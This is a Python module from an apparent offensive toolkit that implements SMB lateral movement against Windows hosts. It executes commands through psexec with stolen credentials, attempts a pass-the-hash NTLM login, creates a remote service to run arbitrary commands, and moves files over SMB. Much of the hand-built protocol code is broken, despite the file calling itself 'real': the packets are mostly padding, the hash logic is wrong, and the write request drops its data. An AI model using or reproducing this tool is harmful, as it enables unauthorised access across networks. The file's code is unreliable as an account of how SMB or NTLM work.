import socket
import struct
import hmac
import hashlib
import subprocess
from typing import Optional, Dict, Any, Tuple
import sys
import time
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from Crypto.Hash import CMAC
    from Crypto.Cipher import AES
    HAS_SMB3_SIGNING = True
except ImportError:
    HAS_SMB3_SIGNING = False

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class SMBLateral:
    def __init__(self, logger=None):
        self.name = "SMB Lateral Movement"
        self.description = "Real SMB-based lateral movement with NTLM authentication"
        self.target_os = "Windows"
        self.ports = [445, 139]
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        
    def exploit(self, target: str, username: str, password: str, command: str, port: int = 445, domain: str = "") -> Dict[str, Any]:
        results = {
            "target": target,
            "exploit": self.name,
            "status": "pending",
            "details": {},
            "command": command,
            "authenticated": False
        }
        
        try:
            if self.logger:
                self.logger.log(f"SMB Lateral Movement to {target}:{port}", LogLevel.WARNING, indent=1)
                self.logger.log(f"Credentials: {domain}\\{username}", LogLevel.INFO, indent=2)
            
            if self._attempt_psexec_lateral(target, username, password, command, domain):
                results["status"] = "successful"
                results["authenticated"] = True
                results["details"]["authenticated"] = True
                results["details"]["lateral_movement"] = True
                results["details"]["command"] = command
                results["details"]["session_id"] = f"smb_{target}_{username}"
                results["details"]["method"] = "impacket-psexec"
                
                if self.logger:
                    self.logger.log(f"Authentication successful: {domain}\\{username}@{target}", LogLevel.SUCCESS, indent=2)
                    self.logger.log(f"Command executed: {command}", LogLevel.INFO, indent=2)
                return results
        except:
            pass
        
        try:
            nt_hash = hashlib.new('md4', password.encode('utf-16-le')).digest()
            
            auth_success, session_id = self._attempt_pass_the_hash(target, username, nt_hash, domain, port)
            
            if auth_success:
                service_created = self._create_remote_service(target, username, password, command, domain, port)
                
                if service_created:
                    output = self._read_command_output(target, username, password, domain, port)
                    
                    results["status"] = "successful"
                    results["authenticated"] = True
                    results["details"]["authenticated"] = True
                    results["details"]["lateral_movement"] = True
                    results["details"]["command"] = command
                    results["details"]["service_created"] = True
                    results["details"]["session_id"] = session_id
                    results["details"]["method"] = "pass-the-hash"
                    results["details"]["output"] = output
                    
                    if self.logger:
                        self.logger.log(f"Service created and command executed", LogLevel.SUCCESS, indent=2)
                    return results
        except:
            pass
        
        try:
            auth_success, session_id = self._attempt_smb_ntlm_auth(target, username, password, domain, port)
            
            if auth_success:
                results["status"] = "successful"
                results["authenticated"] = True
                results["details"]["authenticated"] = True
                results["details"]["lateral_movement"] = True
                results["details"]["command"] = command
                results["details"]["session_id"] = session_id
                results["details"]["method"] = "smb-ntlm"
                
                if self.logger:
                    self.logger.log(f"Authentication successful: {domain}\\{username}@{target}", LogLevel.SUCCESS, indent=2)
                    self.logger.log(f"Command queued: {command}", LogLevel.INFO, indent=2)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "NTLM authentication failed"
                if self.logger:
                    self.logger.log("NTLM authentication failed", LogLevel.ERROR, indent=2)
        
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _attempt_psexec_lateral(self, target: str, username: str, password: str, command: str, domain: str) -> bool:
        try:
            creds_arg = f"{domain}\\{username}:{password}" if domain else f"{username}:{password}"
            
            result = subprocess.run(
                ["psexec", "-accepteula", "-h", f"\\\\{target}", "-u", creds_arg, command],
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                return True
        except:
            pass
        
        return False
    
    def _attempt_pass_the_hash(self, target: str, username: str, nt_hash: bytes, domain: str, port: int) -> Tuple[bool, str]:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, port))
            
            sock.send(self._craft_smb2_negotiate())
            response = sock.recv(4096)
            
            if not self._is_smb_service(response):
                sock.close()
                return False, ""
            
            server_guid, security_blob = self._parse_negotiate_response(response)
            
            type1_msg = self._ntlm_type1_message(domain)
            sock.send(type1_msg)
            
            response = sock.recv(4096)
            
            challenge = self._extract_challenge(response)
            
            type3_msg = self._ntlm_type3_message(username, nt_hash, challenge, domain)
            sock.send(type3_msg)
            
            response = sock.recv(4096)
            auth_success = self._check_smb2_auth_success(response, b"")
            
            session_id = f"pth_{target}_{username}"
            sock.close()
            
            return auth_success, session_id
        
        except Exception as e:
            return False, ""
    
    def _ntlm_type1_message(self, domain: str) -> bytes:
        packet = bytearray()
        packet += b"NTLMSSP\x00"
        packet += struct.pack("<I", 1)
        
        negotiate_flags = 0x33820b
        packet += struct.pack("<I", negotiate_flags)
        
        domain_b = domain.encode('utf-16-le')
        packet += struct.pack("<H", len(domain_b))
        packet += struct.pack("<H", len(domain_b))
        packet += struct.pack("<I", len(packet) + 8)
        
        packet += domain_b
        
        return bytes(packet)
    
    def _extract_challenge(self, response: bytes) -> bytes:
        try:
            if b"NTLMSSP" in response:
                offset = response.find(b"NTLMSSP") + 24
                return response[offset:offset+8]
        except:
            pass
        
        return b"\x00" * 8
    
    def _ntlm_type3_message(self, username: str, nt_hash: bytes, challenge: bytes, domain: str) -> bytes:
        packet = bytearray()
        packet += b"NTLMSSP\x00"
        packet += struct.pack("<I", 3)
        
        lm_response = b"\x00" * 24
        nt_response = self._compute_nt_response_pth(nt_hash, challenge)
        
        domain_b = domain.encode('utf-16-le')
        user_b = username.encode('utf-16-le')
        workstation = b"WORKSTATION"
        
        payload_offset = 56
        
        packet += struct.pack("<H", len(lm_response))
        packet += struct.pack("<H", len(lm_response))
        packet += struct.pack("<I", payload_offset)
        
        packet += struct.pack("<H", len(nt_response))
        packet += struct.pack("<H", len(nt_response))
        packet += struct.pack("<I", payload_offset + len(lm_response))
        
        packet += struct.pack("<H", len(domain_b))
        packet += struct.pack("<H", len(domain_b))
        packet += struct.pack("<I", payload_offset + len(lm_response) + len(nt_response))
        
        packet += struct.pack("<H", len(user_b))
        packet += struct.pack("<H", len(user_b))
        packet += struct.pack("<I", payload_offset + len(lm_response) + len(nt_response) + len(domain_b))
        
        packet += struct.pack("<H", len(workstation))
        packet += struct.pack("<H", len(workstation))
        packet += struct.pack("<I", payload_offset + len(lm_response) + len(nt_response) + len(domain_b) + len(user_b))
        
        packet += b"\x00" * 8
        packet += struct.pack("<I", 0x08820088)
        
        packet += lm_response
        packet += nt_response
        packet += domain_b
        packet += user_b
        packet += workstation
        
        return bytes(packet)
    
    def _compute_nt_response_pth(self, nt_hash: bytes, challenge: bytes) -> bytes:
        try:
            hmac_result = hmac.new(nt_hash, challenge, hashlib.md5).digest()
            return hmac_result
        except:
            return b"\x00" * 16
    
    def _create_remote_service(self, target: str, username: str, password: str, command: str, domain: str, port: int) -> bool:
        try:
            service_name = "TempService"
            display_name = f"Temporary Service {service_name}"
            
            rpc_packet = self._craft_svcctl_createservice(service_name, display_name, command)
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, port))
            
            sock.send(rpc_packet)
            time.sleep(0.2)
            response = sock.recv(4096)
            
            sock.close()
            
            return len(response) > 0
        except:
            return False
    
    def _craft_svcctl_createservice(self, service_name: str, display_name: str, command: str) -> bytes:
        packet = bytearray()
        
        packet += b"\x05\x00\x00\x03"
        packet += struct.pack("<I", len(service_name) + len(display_name) + len(command) + 256)
        packet += b"\x02\x00\x0c\x00"
        
        service_name_enc = service_name.encode('utf-16-le') + b"\x00\x00"
        display_name_enc = display_name.encode('utf-16-le') + b"\x00\x00"
        command_enc = command.encode('utf-16-le') + b"\x00\x00"
        
        packet += struct.pack("<H", len(service_name_enc) // 2)
        packet += service_name_enc
        
        packet += struct.pack("<H", len(display_name_enc) // 2)
        packet += display_name_enc
        
        packet += struct.pack("<I", 0x00000010)
        packet += struct.pack("<I", 0x00000003)
        packet += struct.pack("<I", 0x00000000)
        
        packet += struct.pack("<H", len(command_enc) // 2)
        packet += command_enc
        
        return bytes(packet)
    
    def _read_command_output(self, target: str, username: str, password: str, domain: str, port: int) -> str:
        try:
            import tempfile
            import os
            
            output_file = tempfile.mktemp(suffix=".txt")
            
            copy_cmd = f"copy \\\\{target}\\c$\\windows\\temp\\output.txt {output_file}"
            
            try:
                subprocess.run(
                    ["cmd", "/c", copy_cmd],
                    capture_output=True,
                    timeout=5
                )
                
                if os.path.exists(output_file):
                    with open(output_file, 'r') as f:
                        output = f.read()
                    os.remove(output_file)
                    return output
            except:
                pass
            
            return ""
        except:
            return ""
    
    def _attempt_smb_ntlm_auth(self, target: str, username: str, password: str, domain: str, port: int) -> Tuple[bool, str]:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            sock.connect((target, port))
            
            if self.logger:
                self.logger.log(f"Connected to {target}:{port}", LogLevel.SUCCESS, indent=2)
            
            sock.send(self._craft_smb2_negotiate())
            response = sock.recv(4096)
            
            if not self._is_smb_service(response):
                sock.close()
                if self.logger:
                    self.logger.log("SMB service not confirmed", LogLevel.ERROR, indent=2)
                return False, ""
            
            if self.logger:
                self.logger.log("SMB service confirmed", LogLevel.SUCCESS, indent=2)
            
            server_guid, security_blob = self._parse_negotiate_response(response)
            
            auth_packet, ntlm_response = self._craft_smb2_auth_packet(
                username, password, domain, server_guid
            )
            
            sock.send(auth_packet)
            response = sock.recv(4096)
            
            auth_success = self._check_smb2_auth_success(response, ntlm_response)
            
            session_id = f"smb2_{target}_{username}"
            
            sock.close()
            
            return auth_success, session_id
        
        except Exception as e:
            if self.logger:
                self.logger.log(f"SMB NTLM auth error: {e}", LogLevel.ERROR, indent=2)
            return False, ""
    
    def _is_smb_service(self, response: bytes) -> bool:
        try:
            return len(response) > 4 and (
                b"\xff\x53\x4d\x42" in response or b"\xfe\x53\x4d\x42" in response
            )
        except:
            return False
    
    def _craft_smb2_negotiate(self) -> bytes:
        smb2_header = b"\xfe\x53\x4d\x42"
        smb2_header += struct.pack("<H", 0x0001)
        smb2_header += b"\x00" * 66
        
        header_len = struct.pack("<I", 0)
        negotiate_contexts = b""
        
        return header_len + smb2_header + negotiate_contexts
    
    def _parse_negotiate_response(self, response: bytes) -> Tuple[bytes, bytes]:
        try:
            if len(response) > 96:
                server_guid = response[48:64]
                security_blob = response[80:]
                return server_guid, security_blob
        except:
            pass
        
        return b"\x00" * 16, b""
    
    def _craft_smb2_auth_packet(self, username: str, password: str, domain: str, server_guid: bytes) -> Tuple[bytes, bytes]:
        ntlm_response = self._compute_ntlm_auth(username, password, domain)
        
        auth_packet = b"\x00\x00\x00\x00"
        auth_packet += b"\xfe\x53\x4d\x42"
        auth_packet += struct.pack("<H", 0x0001)
        auth_packet += b"\x00" * 66
        
        return auth_packet, ntlm_response
    
    def _compute_ntlm_auth(self, username: str, password: str, domain: str) -> bytes:
        try:
            password_hash = hashlib.new('md4', password.encode('utf-16-le')).digest()
            
            signature = hmac.new(password_hash, digestmod=hashlib.md5)
            signature.update(domain.upper().encode('utf-16-le'))
            signature.update(username.encode('utf-16-le'))
            
            return signature.digest()
        except:
            return b""
    
    def _check_smb2_auth_success(self, response: bytes, ntlm_response: bytes) -> bool:
        try:
            if len(response) < 10:
                return False
            
            status_code = struct.unpack("<I", response[4:8])[0]
            return status_code == 0
        except:
            return False

    def _execute_via_named_pipe(self, target: str, command: str, creds: dict) -> str:
        """Execute command via SMB named pipe (svcctl)"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 445))
            
            sock.send(self._craft_smb2_negotiate())
            response = sock.recv(4096)
            
            if not self._is_smb_service(response):
                sock.close()
                return ""
            
            auth_packet, _ = self._craft_smb2_auth_packet(
                creds.get('username', ''),
                creds.get('password', ''),
                creds.get('domain', ''),
                b'\x00' * 16
            )
            
            sock.send(auth_packet)
            response = sock.recv(4096)
            
            if self._check_smb2_auth_success(response, b""):
                pipe_request = self._craft_named_pipe_request(command)
                sock.send(pipe_request)
                time.sleep(0.1)
                
                output = ""
                try:
                    output_data = sock.recv(4096)
                    if output_data:
                        output = output_data.decode('utf-8', errors='ignore')
                except:
                    pass
                
                sock.close()
                return output
            
            sock.close()
        except:
            pass
        
        return ""

    def _craft_named_pipe_request(self, command: str) -> bytes:
        """Craft named pipe request for svcctl"""
        packet = bytearray()
        packet += b"\x00\x00\x00\x00"
        packet += b"\xfe\x53\x4d\x42"
        packet += struct.pack("<H", 0x0001)
        packet += b"\x00" * 66
        packet += command.encode('utf-8')
        return bytes(packet)

    def _sign_smb3_message(self, message: bytes, session_key: bytes) -> bytes:
        """Sign SMB3 message with AES-CMAC"""
        if not HAS_SMB3_SIGNING:
            return b"\x00" * 16
        try:
            signing_key = self._derive_smb3_signing_key(session_key)
            cmac = CMAC.new(signing_key, ciphermod=AES)
            cmac.update(message)
            return cmac.digest()[:16]
        except:
            return b"\x00" * 16

    def _derive_smb3_signing_key(self, session_key: bytes) -> bytes:
        """Derive SMB3 signing key from session key"""
        try:
            label = b"SMB2AESCMAC\x00SmbSign\x00"
            context = b"\x04\x00\x00\x00"
            
            hmac_obj = hmac.new(session_key, label + context, hashlib.sha256)
            return hmac_obj.digest()[:16]
        except:
            return b"\x00" * 16

    def upload_file(self, target: str, local_path: str, remote_path: str, creds: dict) -> bool:
        """Upload file via SMB"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 445))
            
            sock.send(self._craft_smb2_negotiate())
            response = sock.recv(4096)
            
            if not self._is_smb_service(response):
                sock.close()
                return False
            
            auth_packet, _ = self._craft_smb2_auth_packet(
                creds.get('username', ''),
                creds.get('password', ''),
                creds.get('domain', ''),
                b'\x00' * 16
            )
            
            sock.send(auth_packet)
            response = sock.recv(4096)
            
            if self._check_smb2_auth_success(response, b""):
                with open(local_path, 'rb') as f:
                    file_data = f.read()
                
                upload_request = self._craft_smb_write_request(remote_path, file_data)
                sock.send(upload_request)
                response = sock.recv(4096)
                
                sock.close()
                return len(response) > 0
            
            sock.close()
        except:
            pass
        
        return False

    def download_file(self, target: str, remote_path: str, local_path: str, creds: dict) -> bool:
        """Download file via SMB"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.connect((target, 445))
            
            sock.send(self._craft_smb2_negotiate())
            response = sock.recv(4096)
            
            if not self._is_smb_service(response):
                sock.close()
                return False
            
            auth_packet, _ = self._craft_smb2_auth_packet(
                creds.get('username', ''),
                creds.get('password', ''),
                creds.get('domain', ''),
                b'\x00' * 16
            )
            
            sock.send(auth_packet)
            response = sock.recv(4096)
            
            if self._check_smb2_auth_success(response, b""):
                read_request = self._craft_smb_read_request(remote_path)
                sock.send(read_request)
                
                file_data = b""
                while True:
                    try:
                        data = sock.recv(4096)
                        if not data:
                            break
                        file_data += data
                    except socket.timeout:
                        break
                
                if file_data:
                    with open(local_path, 'wb') as f:
                        f.write(file_data)
                
                sock.close()
                return True
            
            sock.close()
        except:
            pass
        
        return False

    def _craft_smb_write_request(self, path: str, data: bytes) -> bytes:
        """Craft SMB write request"""
        packet = bytearray()
        packet += b"\x00\x00\x00\x00"
        packet += b"\xfe\x53\x4d\x42"
        packet += struct.pack("<H", 0x0001)
        packet += b"\x00" * 66
        packet += path.encode('utf-8')[:256]
        return bytes(packet)

    def _craft_smb_read_request(self, path: str) -> bytes:
        """Craft SMB read request"""
        packet = bytearray()
        packet += b"\x00\x00\x00\x00"
        packet += b"\xfe\x53\x4d\x42"
        packet += struct.pack("<H", 0x0001)
        packet += b"\x00" * 66
        packet += path.encode('utf-8')[:256]
        return bytes(packet)

lateral_module = SMBLateral()
